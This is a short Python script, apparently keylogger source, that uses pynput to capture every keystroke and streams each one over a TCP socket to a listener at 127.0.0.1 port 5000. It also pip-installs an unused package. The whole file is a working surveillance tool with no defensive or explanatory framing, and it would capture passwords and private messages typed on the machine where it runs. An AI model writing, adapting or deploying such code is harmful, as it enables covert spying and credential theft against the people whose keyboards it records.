import subprocess
import sys

package_name = 'requests'

subprocess.check_call([sys.executable, "-m", "pip", "install", package_name])
from pynput.keyboard import Key, Listener
import socket

SERVER_HOST = '127.0.0.1'
SERVER_PORT = 5000

client_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
client_socket.connect((SERVER_HOST, SERVER_PORT))

def on_press(key):
    try:
        client_socket.send(str(key.char).encode())
    except AttributeError:
        if key == Key.space:
            client_socket.send(' '.encode())
        elif key == Key.enter:
            client_socket.send('\n'.encode())
        else:
            client_socket.send(str(key).encode())

with Listener(on_press=on_press) as listener:
    listener.join()

client_socket.close()